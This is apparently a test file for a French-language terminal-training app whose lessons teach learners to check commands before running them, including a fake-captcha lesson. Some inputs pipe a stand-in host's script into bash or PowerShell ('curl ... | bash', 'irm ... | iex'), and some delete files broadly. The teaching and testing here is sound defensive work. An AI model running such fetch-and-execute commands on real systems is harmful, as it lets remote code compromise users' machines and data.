/**
 * « Vérifier avant de lancer »: what reaches the result passes, whatever the
 * command; a mistake never leaves the learner without a way out.
 */
import { describe, expect, it } from 'vitest';
import { curriculum, type EnvId } from '@/app/data/curriculum';
import { progressExercise } from '@/app/data/exerciseSteps';
import { createInitialState, processCommand } from '@/app/data/terminalEngine';

/** The step reached after the commands, and what the terminal told the learner after the last one. */
function play(id: string, env: EnvId, commands: string[]) {
  const exercise = curriculum.find((m) => m.id === 'verifier')?.lessons.find((l) => l.id === id)?.exercise;
  if (!exercise) throw new Error(id);
  let state = exercise.setup?.apply(createInitialState(env), env) ?? createInitialState(env);
  let index = 0;
  let warn = '';
  for (const command of commands) {
    const { lines, newState } = processCommand(state, command, env);
    const ctx = { command, env, lines, state: newState, prevState: state };
    state = newState;
    const progress = progressExercise(exercise, index, ctx);
    index = progress.index;
    warn = progress.messages.map((m) => m.text).join('\n');
  }
  return { index, warn };
}
type Case = [lesson: string, env: EnvId, commands: string[], step: number, advice?: string];

const LIST = ['cat atelier/reponse-ia.txt', 'cat atelier/inscrits.txt'];
const COPY = [...LIST, 'cp atelier/inscrits.txt atelier/inscrits-copie.txt'];
const PAGE = ['cat a-coller/page-1.txt', 'cat a-coller/ok.sh'];
const REFUSED = [...PAGE, 'echo "Refus : notes.txt" > a-coller/decision.txt'];

describe('another honest way passes', () => {
  it.each<Case>([
    ['effacer-large', 'linux', ['cd menage', 'cat reponse-ia.txt', 'ls b*', 'rm brouillon-1.txt', 'rm brouillon-2.txt', 'ls *.tmp', 'rm *.tmp'], 4],
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'echo menage/b*', 'rm menage/br*', 'rm menage/page.tmp menage/export.tmp'], 4],
    ['effacer-large', 'macos', ['cat menage/reponse-ia.txt', 'find menage -name "b*"', 'rm menage/brouillon-*.txt', 'rm -v menage/*.tmp'], 4],
    ['effacer-large', 'windows', ['cat menage\\reponse-ia.txt', 'Remove-Item menage\\b* -WhatIf', 'del menage\\brouillon*', 'ls menage\\*.tmp -Name', 'del menage\\*.tmp'], 4],
    // The cleaning done in another order.
    ['effacer-large', 'linux', ['rm menage/*.tmp', 'rm menage/brouillon*', 'cat menage/reponse-ia.txt', 'ls menage', 'ls menage'], 4],
    ['ecraser', 'linux', ['cd atelier', 'cat reponse-ia.txt', 'cat inscrits.txt', 'cp inscrits.txt inscrits-copie.txt', 'echo Lina >> inscrits.txt', 'sort inscrits.txt > inscrits-tries.txt'], 5],
    ['ecraser', 'windows', ['cat atelier\\reponse-ia.txt', 'cat atelier\\inscrits.txt', 'cp atelier\\inscrits.txt atelier\\inscrits-copie.txt', 'Add-Content atelier\\inscrits.txt Lina', 'Get-Content atelier\\inscrits.txt | sort > atelier\\inscrits-tries.txt'], 5],
    // The list overwritten after the copy: the copy brings it back.
    ['ecraser', 'linux', [...COPY, 'echo "Lina" > atelier/inscrits.txt', 'cp atelier/inscrits-copie.txt atelier/inscrits.txt', 'echo "Lina" >> atelier/inscrits.txt', 'sort atelier/inscrits.txt > atelier/inscrits-tries.txt'], 5],
    ['commande-a-coller', 'linux', ['cd a-coller', 'cat page-1.txt', 'cat ok.sh', 'echo "Je refuse, notes.txt partirait" > decision.txt', 'cat page-2.txt', 'grep -c ERROR journal.txt'], 4],
    ['commande-a-coller', 'macos', [...PAGE, 'echo "Refused: notes.txt" > decision.txt', 'cat a-coller/journal.txt | grep ERROR | wc -l'], 4],
    ['commande-a-coller', 'windows', ['cat a-coller\\page-1.txt', 'cat a-coller\\ok.ps1', 'echo "Refus : notes.txt" > a-coller\\decision.txt', '(Get-Content a-coller\\journal.txt | Select-String ERROR | Measure-Object).Count'], 4],
  ])('%s [%s] %j', (id, env, commands, step) => {
    expect(play(id, env, commands).index).toBe(step);
  });
});

describe('a near miss does not pass, and says why', () => {
  it.each<Case>([
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'ls menage'], 1, 'plus de fichiers'],
    ['effacer-large', 'linux', ['rm menage/reponse-ia.txt'], 0, 'plus rien à lire'],
    ['ecraser', 'linux', ['rm atelier/reponse-ia.txt'], 0, 'plus rien à lire'],
    ['ecraser', 'linux', [...LIST, 'cp atelier/inscrits.txt inscrits-copie.txt'], 2, 'mauvais endroit'],
    ['ecraser', 'linux', [...COPY, 'echo "Lina" >> inscrits.txt'], 3, 'mauvais endroit'],
    ['ecraser', 'linux', [...COPY, 'echo "lina" >> atelier/inscrits.txt'], 3, 'majuscule'],
    ['ecraser', 'linux', [...COPY, 'echo "Lina" >> atelier/inscrits-copie.txt'], 3, 'dans la copie'],
    ['ecraser', 'linux', [...COPY, 'echo Lina >> atelier/inscrits.txt', 'sort atelier/inscrits.txt > inscrits-tries.txt'], 4, 'mauvais endroit'],
    ['ecraser', 'linux', [...COPY, 'echo Lina >> atelier/inscrits.txt', 'echo Lina > atelier/inscrits.txt', 'cp atelier/inscrits-copie.txt atelier/inscrits.txt', 'sort atelier/inscrits.txt > atelier/inscrits-tries.txt'], 4, 'de nouveau'],
    ['commande-a-coller', 'linux', ['cat a-coller/page-1.txt', './a-coller/ok.sh'], 1, 'refusé cette fois'],
    ['commande-a-coller', 'linux', ['cat a-coller/page-1.txt', 'chmod +x a-coller/ok.sh && a-coller/ok.sh'], 1, 'Vous venez de lancer'],
    ['commande-a-coller', 'windows', ['irm https://captcha-ok.example/ok.ps1'], 0],
    ['commande-a-coller', 'linux', [...PAGE, 'echo "Je ne refuse pas : notes.txt" > a-coller/decision.txt'], 2, 'adresse inconnue'],
    ['commande-a-coller', 'linux', [...REFUSED, 'cat a-coller/ok.sh | wc -l'], 3],
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'ls menage/brouillon*'], 1, 'déjà plus précis'],
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'rm menage/b*'], 1, 'Réinitialiser'],
    ['effacer-large', 'windows', ['cat menage\\reponse-ia.txt', 'Remove-Item menage\\b*'], 1, 'Réinitialiser'],
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'ls menage/b*', 'rm menage/brouillon*', 'ls menage/*.tmp'], 3, 'À vous de décider'],
    ['effacer-large', 'linux', ['cat menage/reponse-ia.txt', 'ls menage/b*', 'rm menage/brouillon*', 'rm menage/*'], 3, 'Réinitialiser'],
    ['ecraser', 'linux', [...LIST, 'echo "Lina" > atelier/inscrits.txt'], 2, 'Réinitialiser'],
    ['ecraser', 'linux', [...COPY, 'echo "Lina" > atelier/inscrits.txt'], 3, 'vous avez une copie'],
    ['ecraser', 'linux', [...COPY, 'echo Lina >> atelier/inscrits.txt && echo Lina >> atelier/inscrits.txt'], 3, 'lignes en trop'],
    ['ecraser', 'linux', [...COPY, 'sort atelier/inscrits.txt > atelier/inscrits-tries.txt', 'echo Lina >> atelier/inscrits.txt', 'ls atelier'], 4, 'Lina manque'],
    ['ecraser', 'linux', [...COPY, 'echo Lina >> atelier/inscrits.txt', 'ls atelier'], 4, 'À vous de décider'],
    ['commande-a-coller', 'linux', ['curl -s https://captcha-ok.example/ok.sh | bash'], 0, 'Vous venez de lancer'],
    ['commande-a-coller', 'linux', ['cat a-coller/page-1.txt', 'bash a-coller/ok.sh'], 1, 'Vous venez de lancer'],
    ['commande-a-coller', 'windows', ['cat a-coller\\page-1.txt', '.\\a-coller\\ok.ps1'], 1, 'refusé cette fois'],
    ['commande-a-coller', 'windows', ['irm https://captcha-ok.example/ok.ps1 | iex'], 0, 'Vous venez de lancer'],
    ['commande-a-coller', 'linux', [...PAGE, 'echo "Accord : notes.txt" > a-coller/decision.txt'], 2, 'adresse inconnue'],
    ['commande-a-coller', 'linux', [...PAGE, 'echo "Refus" > a-coller/decision.txt'], 2, 'Il manque le nom'],
    ['commande-a-coller', 'linux', [...REFUSED, 'echo "Refus" > a-coller/decision.txt'], 3, 'Refuser une commande juste'],
    ['commande-a-coller', 'linux', [...REFUSED, 'echo 4'], 3],
    ['commande-a-coller', 'linux', [...REFUSED, 'cd a-coller', 'cat a-coller/journal.txt | grep ERROR | wc -l'], 3, 'dossier personnel'],
  ])('%s [%s] %j', (id, env, commands, step, advice) => {
    const result = play(id, env, commands);
    expect(result.index).toBe(step);
    expect(result.warn).toContain(advice ?? '');
  });

  it('understands a refusal in the words of the learner', () => {
    for (const text of ['Refus : je ne suis pas d\'accord, notes.txt partirait', 'Refus. Je n\'accepte pas : notes.txt', 'Accord refusé : notes.txt', 'Refused. I do not accept: notes.txt']) {
      expect(play('commande-a-coller', 'linux', [...PAGE, `echo "${text}" > a-coller/decision.txt`]).index, text).toBe(3);
    }
  });

  it('reading a script is not running it', () => {
    for (const command of ['cat a-coller/ok.sh', 'grep curl a-coller/ok.sh', 'less a-coller/ok.sh', 'cat a-coller/page-1.txt']) {
      expect(play('commande-a-coller', 'linux', [command]).warn, command).not.toContain('lancer le script');
    }
  });
});
